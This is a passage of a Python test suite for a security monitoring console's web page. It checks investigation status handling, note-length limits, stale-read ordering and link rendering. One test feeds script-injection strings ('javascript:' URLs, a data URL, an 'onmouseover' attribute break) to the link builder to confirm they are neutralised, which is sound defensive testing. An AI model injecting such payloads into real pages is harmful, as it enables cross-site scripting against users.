        out = self.choices("await pick('k','investigating'); await read(); await pick('k','open'); writes.shift().no(1); await tick(); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual(out["end"], [["k investigating", "k open"], "open"])         # no answer to the first one

    def test_a_bulk_change_and_a_single_one_keep_their_order(self):
        out = self.choices("await bulk(['k','m'],'investigating'); await pick('k','open'); await read(); await read(); await wrote(); await wrote(); out.end=[sent,now.k.status,now.m.status,incNote];")
        self.assertEqual(out["end"], [["m investigating", "k open"], "open", "investigating", ""])
        out = self.choices("await pick('k','investigating'); await bulk(['k','m'],'open'); await read(1); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual(out["end"], [["k,m open"], "open"])
        out = self.choices("await bulk(['k','m'],'investigating'); await read(); await pick('k','open'); out.waits=[sent.length,reads.length]; await wrote(); await read(); await wrote(); out.end=[sent,now.k.status,now.m.status];")
        self.assertEqual((out["waits"], out["end"]), ([1, 0], [["k,m investigating", "k open"], "open", "investigating"]))
        out = self.choices("await pick('k','investigating'); await read(); await bulk(['k','m'],'open'); out.waits=[sent.length,reads.length]; await wrote(); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual((out["waits"], out["end"]), ([1, 0], [["k investigating", "k,m open"], "open"]))
        out = self.choices("""const many=Array.from({length:5002},(_,i)=>'n'+i); lastIncidents=many.map(i=>K(i)); now=Object.fromEntries(lastIncidents.map(c=>[c.id,c])); lastIncShownIds=many; await bulk(many,'investigating'); await read();
out.first=bodies[0].ids.length; await pick('n5001','open'); await wrote(); out.second=bodies.slice(1).map(b=>[b.ids,b.status]); await read(); await wrote(); await wrote(); out.end=[now.n5000.status,now.n5001.status,bodies.length,incNote];""")
        self.assertEqual((out["first"], out["second"]), (5000, [[["n5000"], "investigating"]]))         # chosen while the first part was on its way
        self.assertEqual(out["end"], ["investigating", "open", 3, ""])
        out = self.choices("""const many=Array.from({length:5003},(_,i)=>'n'+i); lastIncidents=many.map(i=>K(i)); now=Object.fromEntries(lastIncidents.map(c=>[c.id,c])); lastIncShownIds=many; await bulk(many,'investigating'); await read();
await pick('n5001','open'); writes.shift().say({ok:false,error:'the disk is full'}); await tick(); out.said=incNote; await read(); await wrote();""")
        self.assertEqual(out["said"], "The disk is full. 2 investigations were not sent.")

    def test_a_single_change_that_is_saved_first_leaves_the_rest_of_a_bulk_one(self):
        start = "await bulk(['k','m'],'investigating'); await pick('k','%s'); %s await read(1); await wrote(); %s await read(); if(writes.length) await wrote(); out.end=[sent,now.k.status,now.m.status,incNote];"
        self.assertEqual(self.choices(start % ("open", "", "out.kept=[...incSel];") + " out.kept2=[...incSel];"),
                         {"kept": ["m"], "end": [["k open", "m investigating"], "open", "investigating", ""], "kept2": []})
        # What became of #k since is no business of the bulk change: closed and out of the list, or with an alert more.
        for since in ("now.k.status='closed'; lastIncidents=copy().filter(c=>c.id!=='k'); lastIncShownIds=['m','u'];", "lastIncidents=copy(); now.k.members.push('new');"):
            out = self.choices("await bulk(['k','m'],'investigating'); await pick('k','open'); await read(1); await wrote(); reads.length=0; " + since + " await bulk(['k','m'],'investigating'); await pick('k','open'); "
                               "reads.splice(1,1); incSel.delete('k'); await read(); await wrote(); out.end=[sent.slice(1),now.m.status,incNote];")
            self.assertEqual(out["end"], [["m investigating"], "investigating", ""], since)
        # The reader still has the last word on the others, and on a new one.
        for then, left in (("incSel.delete('m');", []), ("incSel.add('u');", ["m", "u"]), ("incSel.clear();", [])):
            out = self.choices(start % ("open", "", then) + " out.kept=[...incSel];")
            self.assertEqual((out["end"], out["kept"]), ([["k open"], "open", "open", "The selection changed. Nothing was changed. Check what is still selected and choose again."], left), then)
        out = self.choices("now.m.members.push('new'); " + start % ("open", "", ""))         # and an alert that joined #m still stops it
        self.assertEqual(out["end"][:3], [["k open"], "open", "open"])
        self.assertIn("#m (+1). Nothing was changed.", out["end"][3])

    def test_a_confirmed_closure_keeps_its_place_too(self):
        out = self.choices("await pick('k','investigating'); await pick('k','closed:Benign'); await confirm_('why'); await read(1); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual(out["end"], [["k closed why"], "closed"])
        out = self.choices("await pick('k','investigating'); await read(); await pick('k','closed:Benign'); await confirm_('why'); out.waits=[sent.length,reads.length]; await wrote(); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual((out["waits"], out["end"]), ([1, 0], [["k investigating", "k closed why"], "closed"]))
        out = self.choices("""await pick('k','investigating'); await pick('k','closed:Benign'); await confirm_('why'); await read(); await read(); out.between=[sent.slice(),reads.length]; await wrote(); await read(); await wrote(); out.end=[sent,now.k.status];""")
        self.assertEqual((out["between"], out["end"]), ([["k investigating"], 0], [["k investigating", "k closed why"], "closed"]))      # it went out during the check: checked again
        out = self.choices("await pick('k','closed:Benign'); await confirm_('why'); await read(); await pick('k','open'); await wrote(); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual(out["end"], [["k closed why", "k open"], "open"])
        out = self.choices("await pick('k','investigating'); await pick('k','closed:Benign'); closeModalCancel(); await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual(out["end"], [["k investigating"], "investigating"])          # cancelled, so the choice before it stands
        out = self.choices("await bulk(['k','m'],'closed:Benign'); await confirm_('why'); await pick('k','open'); await read(); await read(); await wrote(); await wrote(); out.end=[sent.sort(),now.k.status,now.m.status];")
        self.assertEqual(out["end"], [["k open", "m closed why"], "open", "closed"])
        if "function incidentsFullyClosedBy(" in self.page:           # closing the last open alert closes its investigation
            out = self.choices("""raw.meta={incidents:{incidents:[now.k]}}; let saved; triageSet=()=>new Promise(r=>{ saved=r; }); openCloseModal({id:'a'},'Benign'); await confirm_('why'); await pick('k','investigating'); saved(true); await tick();
await read(); await wrote(); out.end=[sent,now.k.status];""")
            self.assertEqual(out["end"], [["k investigating"], "investigating"])
            out = self.choices("""raw.meta={incidents:{incidents:[now.k]}}; await pick('k','investigating'); await read(); openCloseModal({id:'a'},'Benign'); await confirm_('why'); out.waits=sent.length; await wrote(); await wrote(); out.end=[sent,now.k.status];""")
            self.assertEqual((out["waits"], out["end"]), (1, [["k investigating", "k closed why"], "closed"]))

    def test_an_older_check_does_not_replace_a_newer_list(self):
        out = self.choices("""now.k.members.push('y'); await pick('k','investigating'); now.u.members.push('x'); await pick('u','open'); await read(1); out.newer=lastIncidents[2].members; await read(); out.kept=lastIncidents[2].members; out.sent=sent;""")
        self.assertEqual(out, {"newer": ["c", "x"], "kept": ["c", "x"], "sent": []})
        out = self.choices("await pick('k','closed:Benign'); const n=drawn; closeModalCancel(); out.redrawn=drawn-n;")
        self.assertEqual(out["redrawn"], 1)                        # so the menu says what the investigation really is
        out = self.choices("for(const [k,t] of [['inc',{inc:'k'}],['incs',{incs:['k','m']}],['id',{id:'z'}],['ids',{ids:['y','z']}]]){ openCloseModal(t,'Benign'); out[k]=el('closeModalBtn').textContent; closeModalCancel(); } reads=[];")
        self.assertEqual(out, {"inc": "Close investigation", "incs": "Close investigations", "id": "Close alert", "ids": "Close alerts"})

    def test_a_text_that_is_too_long_is_not_sent_and_stays(self):
        self.assertEqual(self.js(self.PRINT + self.limits() + "print_([tooLong('note','x'.repeat(4000)),tooLong('note','😀'.repeat(4000)),tooLong('note','x'.repeat(4001)),tooLong('title',null),"
                                 "textRoom('note',''),textRoom('note',' x\\ny '),textRoom('closing note','é'.repeat(1234)),withCommas(1234567)]);"),
                         ["", "", "The note is 4,001 characters long. The limit is 4,000.", "", "Up to 4,000 characters", "3 of 4,000 characters",
                          "The closing note is 1,234 characters long. The limit is 1,000.", "1,234,567"])
        long = "'n'.repeat(3990)+'\\nfinal disposition'"
        out = self.queue("""const ta=el('incnote_k'); ta.id='incnote_k'; ta.value=%s; sent=[]; toasts=[]; incAddNote('k'); await tick(); out.note=[sent.length,ta.value===%s,toasts.slice(),el('incnote_k_room').textContent,/over/.test(el('incnote_k_room').className)];
ta.value='n'.repeat(4000); incAddNote('k'); await tick(); out.fits=[sent.length,sent[0][1].text.length,ta.value,el('incnote_k_room').textContent];
const asked=[]; prompt=(q,v)=>{ asked.push([q,v.length]); return asked.length===1?'t'.repeat(121):asked.length===2?'t'.repeat(120):null; }; sent=[]; incSetTitle('k'); await tick(); out.title=[asked.slice(),sent.map(s=>s[1].title.length)];
prompt=(q,v)=>asked.push(1)&&asked.length>4?null:'t'.repeat(121); sent=[]; incSetTitle('k'); await tick(); out.dropped=sent.length;
incPickIds=['A']; incPickBulk=false; el('incPickSel').value='new'; el('incPickTitle').value='t'.repeat(121); incPickConfirm(); await tick(); out.pick=[sent.length,el('incPickNote').textContent,el('incPickTitle').value.length,incPickIds.length];
el('incPickSel').value='k'; incPickConfirm(); await tick(); out.existing=sent.length;""" % (long, long))
        said = "The note is 4,008 characters long. The limit is 4,000."
        self.assertEqual(out["note"], [0, True, [said + " It was not saved. It is still in the box."], said, True])
        self.assertEqual(out["fits"], [1, 4000, "", "Up to 4,000 characters"])
        self.assertEqual(out["title"], [[["Case title:", 0], ["The title is 121 characters long. The limit is 120. Case title:", 121]], [120]])
        self.assertEqual(out["dropped"], 0)
        self.assertEqual(out["pick"], [0, "The title is 121 characters long. The limit is 120. Nothing was added yet. Shorten it and add again.", 121, 1])
        self.assertEqual(out["existing"], 1)                       # a title only goes with a new one
        said = "The closing note is 1,001 characters long. The limit is 1,000."
        for ask in ("await pick('k','closed:Benign');", "await bulk(['k','m'],'closed:Benign');", "openCloseModal({id:'a'},'Benign');", "openCloseModal({ids:['a','b']},'Benign');"):
            out = self.choices("let n=0; triageSet=triageSetMany=async()=>{ n++; return true; }; " + ask + " await confirm_('x'.repeat(1001)); reads=reads.filter(r=>!r.ai); out.end=[sent.length,reads.length,n]; out.dialog=dialog(); closeModalCancel();")
            self.assertEqual((out["end"], out["dialog"]), ([0, 0, 0], ["flex", "x" * 1001, said + " Nothing was closed. Shorten it and confirm again."]), ask)
        out = self.choices("""await pick('k','closed:Benign'); await confirm_('😀'.repeat(1000)); await read(); out.sent=[...bodies[0].note].length;
writes.shift().say({ok:false,field:'closing note',limit:9,error:'The closing note is 1,000 characters long. The limit is 9.'}); await tick(); out.dialog=dialog(); out.sub=closePending.sub; closeModalCancel();""")
        self.assertEqual(out, {"sent": 1000, "sub": "Benign", "dialog": ["flex", "😀" * 1000, "The closing note is 1,000 characters long. The limit is 9. Shorten it and confirm again."]})

    def test_a_long_note_on_a_vulnerability_is_not_sent(self):
        out = self.js(self.PRINT + self.limits() + """var sent=[], toasts=[], box={value:'x'.repeat(1001)}, document={getElementById:()=>box}, renderVulns=()=>{}, toastShow=(t,x)=>toasts.push(x), fetch=u=>{ sent.push(u.length); return {then:()=>({then:()=>({catch(){}})})}; };
""" + function(self.page, "vulnRemediate") + "vulnRemediate('s','patched'); const no=[sent.length,box.value.length]; box.value='x'.repeat(1000); vulnRemediate('s','patched'); print_([no,sent.length,toasts]);")
        self.assertEqual(out, [[0, 1001], 1, ["The vulnerability note is 1,001 characters long. The limit is 1,000. Nothing was changed. It is still in the box."]])

    def test_a_case_whose_severity_was_raised_can_be_drawn(self):
        names = ("incidentCard", "esc", "jsq", "cap", "plural", "triageIncSelectHTML", "stateTag", "sentence") + (("escAttr",) if "function escAttr(" in self.page else ())
        out = self.js(self.PRINT + """
var SEV_COLOR={}, incAlone=new Set(), incSel=new Set(), incOpenSet=new Set(), casePlanHTML=()=>'', sevChip=()=>'', stateTag=()=>'';
""" + re.search(r"^const incDrafts=.*$", self.page, re.M).group(0).split(" let ")[0] + "\n" + self.limits() + "".join(function(self.page, n) for n in names if n != "stateTag") + """
const c={id:'k',size:2,status:'open',events:[{kind:'severity',ts:1,detail:'medium to "high" <b>'}]}; const h=incidentCard(c); c.events=[]; print_([/title="medium to &quot;high&quot; &lt;b&gt;">. escalated/.test(h), /escalated/.test(incidentCard(c))]);""")
        self.assertEqual(out, [True, False])

    def test_a_long_ai_analysis_says_that_it_was_cut(self):
        script = "for(const n of [1000,1001]){ text='😀'.repeat(n); openCloseModal({id:'a'},'Benign'); await tick(); out[n]=[[...el('closeNote').value].length,el('closeNote').value.endsWith('…'),el('closeModalSub').textContent,el('closeNote_room').textContent]; closeModalCancel(); }"
        fetched = "function aiLoggedAnalysis(" not in self.page
        out = self.choices("let text=''; " + ("fetch=async()=>({json:()=>({analysis:{text}})}); " if fetched else "aiLoggedAnalysis=()=>text; ") + script)
        self.assertEqual(out["1000"][:2] + out["1001"][:2], [1000, False, 1000, True])
        self.assertIn("pre-filled with the AI analysis (edit before closing)", out["1000"][2])
        self.assertIn("pre-filled with the start of the AI analysis, which is too long for a note (edit before closing)", out["1001"][2])
        self.assertEqual(out["1001"][3], "1,000 of 1,000 characters")
        if fetched:                                                # it comes later: not into the dialog of another alert
            out = self.choices("let give; fetch=()=>new Promise(r=>{ give=give||(t=>r({json:()=>({analysis:{text:t}})})); }); openCloseModal({id:'a'},'Benign'); closeModalCancel(); openCloseModal({id:'b'},'Benign'); give('about a'); await tick(); out.b=el('closeNote').value;")
            self.assertEqual(out["b"], "")

    def test_a_time_limit_starts_when_the_request_is_sent(self):
        i = self.page.index("function go(){", self.page.index("  window.fetch = function(input, init){"))
        copy = re.search(r"return _fetch\(input, (Object\.assign\(.*?\{headers:h\}\))\)", self.page[i:]).group(1)
        out = self.js(self.PRINT + function(self.page, "within") + """var now=0, AbortSignal={timeout:ms=>({at:now+ms})}, h=1, init=within(60000);
now=500000; const a=%s; now=600000; const b=%s; print_([a.signal.at,b.signal.at]);""" % (copy, copy))
        self.assertEqual(out, [560000, 660000])                    # signing in took minutes, and it is asked again

    def test_an_older_read_never_replaces_a_newer_one(self):
        out = self.js(self.PRINT + self.WAIT + """
var els={}, el=id=>els[id]||(els[id]={style:{display:'none'},textContent:''}), document={getElementById:el}, held=[], cbs=0, pills=0, drawn=0;
var fetch=(u,o)=>new Promise((ok,no)=>held.push({ok:d=>ok({ok:true,json:async()=>d}),no:()=>no(new Error('offline'))}));
var raw={meta:{}}, currentTab='overview', snapFailed=false, lastFetch=0, selId=null, mergeSnapshot=()=>{}, detectAndNotify=()=>{}, updateMeta=()=>{}, rebuildView=()=>{}, fetchHistAlerts=()=>{}, triageSelectOpen=()=>false, selOwnsDetail=()=>false, renderOverview=()=>{ drawn++; };
var respState=null, respReadAt=0, respFailed=false, respRenderPill=()=>{ pills++; }, respRender=()=>{}, snapSeq=0, snapDone=0, snapBusy=0, respSeq=0, respDone=0, respBusy=0;
""" + "".join(function(self.page, f) for f in ("within", "fetchSnapshot", "respTake", "respRefresh")) + """
var S=n=>({nodes:[],meta:{epoch:n}}), I=a=>({isolation:{active:a}}), iso=()=>respState&&respState.isolation.active;
(async()=>{ const out={}; const two=f=>{ held=[]; f(); f(); };
two(()=>fetchSnapshot(true)); held[1].ok(S(2)); await tick(); held[0].ok(S(1)); await tick(); out.late=raw.meta.epoch; two(()=>fetchSnapshot(true)); held[0].ok(S(3)); await tick(); const a=raw.meta.epoch; held[1].ok(S(4)); await tick(); out.inorder=[a,raw.meta.epoch];
two(()=>fetchSnapshot(true)); held[1].ok(S(5)); await tick(); held[0].no(); await tick(); out.lateError=snapFailed; two(()=>fetchSnapshot(true)); held[1].no(); await tick(); held[0].ok(S(6)); await tick(); out.newerFailed=[snapFailed,raw.meta.epoch];
held=[]; fetchSnapshot(false); fetchSnapshot(false); fetchSnapshot(false); const n=held.length; fetchSnapshot(true); out.polls=[n,held.length]; held[1].ok(S(7)); await tick(); held[0].no(); await tick(); held=[]; fetchSnapshot(false); out.resumes=[held.length,raw.meta.epoch,snapFailed];
two(()=>respRefresh(()=>cbs++)); held[1].ok(I(true)); await tick(); held[0].ok(I(false)); await tick(); out.isolation=[iso(),cbs]; two(()=>respRefresh()); held[1].ok(I(true)); await tick(); held[0].no(); await tick(); out.respError=respFailed;
two(()=>respRefresh()); held[1].no(); await tick(); held[0].ok(I(false)); await tick(); out.respFailedStays=[respFailed,iso()]; held=[]; respRefresh(); respTake(I(true)); held[0].ok(I(false)); await tick(); out.action=[iso(),respFailed,respBusy]; print_(out); })().catch(e=>print_({error:String(e&&e.stack||e)}));""")
        self.assertEqual(out, {"late": 2, "inorder": [3, 4], "lateError": False, "newerFailed": [True, 5], "polls": [1, 2], "resumes": [1, 7, False],
                               "isolation": [True, 2], "respError": False, "respFailedStays": [True, True], "action": [True, False, 0]})
        self.assertNotRegex(self.page, r"respState=res\.status")
        self.assertIn("if(!respBusy) respRefresh();", self.page)

    def test_what_an_action_answered_stays_when_reads_are_late_or_fail(self):
        page, linux = self.page, "respIsolate" not in self.page
        names = ["within", "respTake", "respRefresh", "respAdopt", "respRedraw", "respAfterAction", "respUndo", "respDo", "caseRun"] + ([] if linux else ["respIsolate", "respUnisolate"])
        out = self.js(self.PRINT + self.WAIT + """var els={}, el=id=>els[id]=els[id]||{style:{},innerHTML:''}, document={getElementById:el};
var gets=[], posts=[], toasts=[], pills=[], details=[], modal=[], over=0, confirm=()=>true, prompt=()=>'', alert=()=>{}, refreshNow=()=>{}, toastShow=(a,b)=>toasts.push(b), selId='A', currentTab='overview', huntSelIdx=null, CASEPLAN={}, caseRedraw=()=>{}, caseLoadPlan=()=>{}, renderHuntDetail=()=>{}, respShowResult=()=>{};
var mode=()=>respState&&(respState.active||[]).length, renderDetail=()=>details.push(mode()), renderOverview=()=>{ over++; }, respRenderPill=()=>pills.push(mode()), respRender=()=>modal.push(mode());
var fetch=(u,o)=>new Promise((ok,no)=>{ (o&&o.method==='POST'?posts:gets).push({ok:d=>ok({ok:true,json:async()=>d}),no:()=>no(new Error('offline'))}); });
var respState=null, respReadAt=0, respFailed=false, respPending=false, respSeq=0, respDone=0, respBusy=0; el('respModal').style={display:'flex'};
""" + "".join(function(page, f) for f in names) + """
var S=n=>({mode:'defensive',capabilities:[],active:Array(n).fill({})}), run=async(go,was,ans,late)=>{ respState=S(was); respFailed=respPending=false; gets=[]; posts=[]; pills=[]; details=[]; modal=[]; toasts=[]; over=0;
  respRefresh(); const old=gets[0]; go(); posts[0].ok(ans); await tick(); const at=[mode(),pills.length>0,details.length>0,modal.length>0,over>0,respPending]; old.ok(S(was)); await tick(); const poll=mode(); over=0; gets[1].no(); await tick(); at.push(over>0); return {at,poll,after:mode(),failed:respFailed,pending:respPending,toast:toasts[0]}; };
(async()=>{ const out={};
out.undo=await run(()=>respUndo('t'),1,{ok:true,status:S(0)}); out.act=await run(()=>respDo('x',{pid:1},'A'),0,{ok:true,status:S(1)}); out.cases=await run(()=>{ CASEPLAN.k={plan:{steps:[],members:1}}; caseRun('k'); },0,{ok:true,ran:[1],status:S(1)});
out.partly=await run(()=>respUndo('t'),2,{ok:false,error:'no',status:S(1)});
out.none=await run(()=>respUndo('t'),1,{ok:true}); gets=[]; respRefresh(); gets[0].ok(S(0)); await tick(); out.read=[mode(),respFailed,respPending];
out.refused=await run(()=>respUndo('t'),1,{ok:false,error:'no'});
if(typeof respIsolate==='function'){ out.iso=await run(()=>respIsolate(),0,{ok:true,status:S(1)}); out.un=await run(()=>respUnisolate(),1,{ok:true,status:S(0)}); }
print_(out); })().catch(e=>print_({error:String(e&&e.stack||e)}));""")
        done = [("undo", 0), ("act", 1), ("cases", 1)] + ([] if linux else [("iso", 1), ("un", 0)])
        for name, n in done:                                   # at once, after the old poll, and after the new read failed
            got = out[name]
            self.assertEqual((name, got["at"], got["poll"], got["after"], got["failed"], got["pending"]), (name, [n, True, True, True, True, False, True], n, n, True, False))
        self.assertEqual([out["partly"]["at"][0], out["partly"]["after"], out["partly"]["toast"]], [1, 1, "no"])
        self.assertEqual([out["none"]["at"][5], out["none"]["poll"], out["none"]["failed"], out["none"]["pending"]], [True, 1, True, True])   # said to be old
        self.assertEqual(out["read"], [0, False, False])
        self.assertEqual([out["refused"]["at"][5], out["refused"]["toast"]], [False, "no"])
        self.assertIn("before the latest action", function(page, "ovResponse"))

    def test_the_closed_view_says_what_it_has_read(self):
        page = self.page
        out = self.queue("""var held2=[], now=1e12, D=Date; Date=class extends D{ static now(){ return now; } }; document.hidden=false; alertsBusy=false; alertsStale=true; renderOverview=nop; triageSelectOpen=()=>false;
fetch=(u,o)=>new Promise((ok,no)=>held2.push({u,signal:!!(o&&o.signal),ok:l=>ok({json:()=>({alerts:l})}),no:()=>no(1)}));
alertItems=()=>histAlerts.map(a=>N(a.node_id,'low',9,{triage:{status:a.triage_status}})); histAlerts=[]; alertsFullAt=0; alertsReadAt=0;
currentTab='overview'; fetchHistAlerts(); held2.pop().ok([]); await tick(); currentTab='alerts'; const say=()=>el('alerts').innerHTML.replace(/<select.*?<.select>/gs,'').replace(/<[^>]*>/g,' ').replace(/\\s+/g,' '), has=()=>[/Loading closed/.test(say()),/could not be read/.test(say()),/No closed alerts/.test(say()),/Closed …/.test(say())];
setAlertView('closed'); out.pending=has(); out.url=held2[0].u; held2.pop().no(); await tick(); out.failed=has(); fetchHistAlerts(); out.next=held2[0].u; held2.pop().ok([]); await tick(); out.still=has(); now+=61000; fetchHistAlerts(); const a1=held2[0].u; now+=60000; held2.pop().no(); await tick(); fetchHistAlerts(); out.stalled=[a1,held2[0].u]; held2.pop().ok([]); await tick(); now+=61000; fetchHistAlerts(); out.again=held2[0].u; held2.pop().ok([{node_id:'c1',triage_status:'closed'}]); await tick(); out.read=[has(),shown()];
now+=400000; fetchHistAlerts(); held2.pop().no(); await tick(); out.stale=[shown(),/Closed alerts were last read .* UTC/.test(say())]; now+=61000; fetchHistAlerts(); held2.pop().ok([{node_id:'c1',triage_status:'closed'}]); await tick();
now+=400000; triageSelectOpen=()=>true; fetchHistAlerts(); held2.pop().no(); await tick(); triageSelectOpen=()=>false; out.menu=/last read/.test(say()); fetchHistAlerts(); held2.pop().ok([]); await tick(); out.menu=[out.menu,/last read/.test(say())]; now+=61000; fetchHistAlerts(); held2.pop().ok([]); await tick(); out.none=has();
now+=400000; fetchHistAlerts(); held2.pop().ok(null); await tick(); out.shape=/Closed alerts were last read/.test(say()); setAlertView('closed'); out.asked=held2.length; held2.pop().ok([]); await tick();
now+=400000; pendingAlertOpen='x'; fetchHistAlerts(30000); held2.pop().no(); await tick(); fetchHistAlerts(); out.link=[held2.length,held2[0].u]; held2.pop().ok([]); await tick(); out.quiet=[held2.length,pendingAlertOpen]; now+=61000; fetchHistAlerts(); held2.pop().ok([]); await tick(); if(held2.length) held2.pop().ok([]); await tick(); out.settled=[pendingAlertOpen,alertNote];
Date=D;""".replace("var held2", "\n" + "".join(function(page, f) for f in ("wantsFullAlerts", "takeAlerts", "fetchHistAlerts")).replace("function fetchHistAlerts", "fetchHistAlerts=function")
                                                .replace("function wantsFullAlerts", "var wantsFullAlerts=function") + "var alertsBusy, alertsStale, renderOverview, triageSelectOpen, held2", 1))
        self.assertEqual(out["url"], "/api/alerts?all=1&brief=1")
        self.assertEqual([out["pending"], out["failed"]], [[True, False, False, True], [False, True, False, True]])
        self.assertEqual([out["next"], out["still"]], ["/api/alerts", out["failed"]])       # the open alerts stay fresh in the meantime
        self.assertEqual(out["stalled"], [out["url"], "/api/alerts"])     # also after a read that took the whole minute to fail
        self.assertEqual([out["again"], out["read"]], [out["url"], [[False, False, False, False], ["c1"]]])
        self.assertEqual([out["stale"], out["none"], out["shape"], out["asked"]], [[["c1"], True], [False, False, True, False], True, 1])
        self.assertEqual(out["menu"], [False, True])               # not under an open menu, but at the next chance
        self.assertEqual([out["link"], out["quiet"]], [[1, "/api/alerts"], [0, "x"]])      # no request after another while the read fails
        self.assertEqual(out["settled"], [None, "The alert you opened is no longer in this agent’s list."])
        self.assertIn("within(60000)", function(page, "fetchHistAlerts"))                  # an answer that never comes is given up on

    def test_focus_follows_the_item_not_its_place(self):
        out = self.js(self.PRINT + """var said={textContent:''}, on=null, document={getElementById:()=>said};
var B=(k,t)=>({tagName:'BUTTON',dataset:{fk:k},textContent:t||k,focus(){ on=k; }}), tile=(n,b)=>({dataset:{tile:n},tagName:'SECTION',b,focus(){ on=n; },querySelector:()=>b[0]||null});
var body=ts=>({querySelectorAll:q=>q==='[data-fk]'?ts.flatMap(t=>t.b):ts,tagName:'DIV',focus(){ on='body'; }}), out=[];
""" + function(self.page, "ovRefocus") + """
var go=(ts,key,t)=>{ on=null; said.textContent=''; ovRefocus(body(ts),{key,tile:t}); out.push([on,said.textContent]); }, q=B('queue','Review queue →');
go([tile('alerts',[q,B('alert:B'),B('alert:A')])],'alert:A','alerts'); go([tile('alerts',[q,B('alert:C'),B('alert:B'),B('alert:A')])],'alert:A','alerts'); go([tile('alerts',[q,B('alert:B')])],'alert:A','alerts');
go([tile('cases',[B('tab:incidents','View all →')])],'case:1','cases'); go([tile('Host protection',[])],'kernel','Host protection'); print_(out);""")
        self.assertEqual(out, [["alert:A", ""], ["alert:A", ""], ["queue", "That alert is no longer listed here. Focus moved to Review queue."],
                               ["tab:incidents", "That investigation is no longer listed here. Focus moved to View all."],
                               ["Host protection", "That item is no longer listed here."]])
        block = self.page[self.page.index("// ---- Overview:"):self.page.index("function renderOverview(")]
        for b in re.findall(r"<button[^>]*>", block):
            self.assertIn("data-fk=", b)

    TITLES = ("Endpoint overview", "Alerts", "Investigations", "Event timeline", "Process tree", "Authentications", "Hunt", "Detections",
              "Response actions", "ATT&CK coverage", "Vulnerabilities", "AI surface inventory", "PQC coverage", "Adversary overlap",
              "Indicators", "Exploited now", "Briefings", "Sensor health", "Response metrics")

    def test_hunt_has_two_separate_mode_buttons_above_the_queries(self):
        p = self.page
        group = p[p.index('<div class="hmode"'):p.index('<section class="hwork"')]
        self.assertEqual(re.findall(r'aria-pressed="(\w+)" data-hmode="(\w+)"', group), [("true", "sql"), ("false", "vql")])
        self.assertNotIn("hchip", group)                      # never the look of a query pill
        self.assertLess(p.index('<section class="hwork"'), p.index('id="huntChips"'))
        for pane in ("huntChips", "vqlChips", "huntSqlPane", "huntVqlPane", "huntResults"):
            self.assertIn('id="%s"' % pane, p[p.index('<section class="hwork"'):p.index("</section>", p.index('<section class="hwork"'))])

    def test_hunt_mode_is_named_in_words(self):
        out = self.js("""var els={}, el=id=>els[id]||(els[id]={id,style:{},dataset:{},textContent:'',innerHTML:'',scrollIntoView(){}});
var mk=m=>({dataset:{hmode:m},em:{},a:{},on:null,classList:{toggle(c,v){ this.v=v; }},setAttribute(k,v){ this.a[k]=v; },querySelector(){ return this.em; }}), bs=[mk('sql'),mk('vql')];
var document={getElementById:el,querySelectorAll:()=>bs}, g=el, huntModeCur='sql';
var vqlInit=()=>{}, huntRows=[], huntCols=[], huntSelIdx=null, huntSeq=0, currentTab="hunt", renderDetailPlaceholder=()=>{};
""" + function(self.page, "huntBegin") + function(self.page, "huntMode") + """
var r=[]; for(const m of ['vql','sql']){ huntMode(m); r.push([el('huntWork').dataset.mode,el('huntModeName').textContent,el('huntModeWhat').textContent,el('huntLbl').textContent,bs.map(b=>b.em.textContent),bs.map(b=>String(b.a['aria-pressed']))]); }
(typeof print==='function'?print:console.log)(JSON.stringify(r));""")
        here = "this Mac" if re.search(r"Run VQL on This Mac\b", self.page) else "this computer"
        self.assertEqual(out, [
            ["vql", "Velociraptor mode", "Querying %s live" % here, "Ready-made Velociraptor queries", ["Switch", "In use"], ["false", "true"]],
            ["sql", "SQL mode", "Searching recorded history", "Ready-made SQL queries", ["In use", "Switch"], ["true", "false"]]])

    def test_every_page_has_its_title_in_the_shared_style(self):
        for title in self.TITLES:
            self.assertTrue('class="ptitle">%s</h2>' % title in self.page or "pageHead('%s'," % title in self.page, title)

    def test_only_web_addresses_become_links(self):
        """Reference links come with vulnerability records from outside."""
        out = self.js(function(self.page, "esc") + function(self.page, "webLink") + """
(typeof print==='function'?print:console.log)(JSON.stringify(['https://a.example/x','HTTP://a.example','javascript:alert(1)',' javascript:alert(1)','data:text/html,x','java\\nscript:x',null,'https://a.example/"onmouseover="x'].map(u=>webLink(u,'t','s'))));""")
        self.assertEqual([x.startswith("<a ") for x in out], [True, True, False, False, False, False, False, True])
        self.assertNotIn('"onmouseover', out[-1])
        self.assertEqual(len(re.findall(r"references.{0,400}?webLink\(", self.page, re.S)) > 0, True)

    def test_nothing_uses_the_old_sensor_cards(self):
        """Their styles are gone, so a leftover card would show up as bare text."""
        self.assertNotRegex(self.page, r"\bscard\b")

    def test_both_consoles_share_the_same_overview(self):
        other = os.path.join(AGENT_DIR, "linux", "index.html")
        if not os.path.exists(other):
            other = os.path.join(os.path.dirname(AGENT_DIR), "index.html")
        if not os.path.exists(other):
            self.skipTest("only one agent here")
        def part(p):
            s = p[p.index("// ---- Overview:"):]
            return s[:s.index("function renderOverview(")] + "".join(function(p, f) for f in ("renderOverview",) + self.EVIDENCE)
        self.assertEqual(part(self.page), part(read(other)))


if __name__ == "__main__":
    unittest.main()
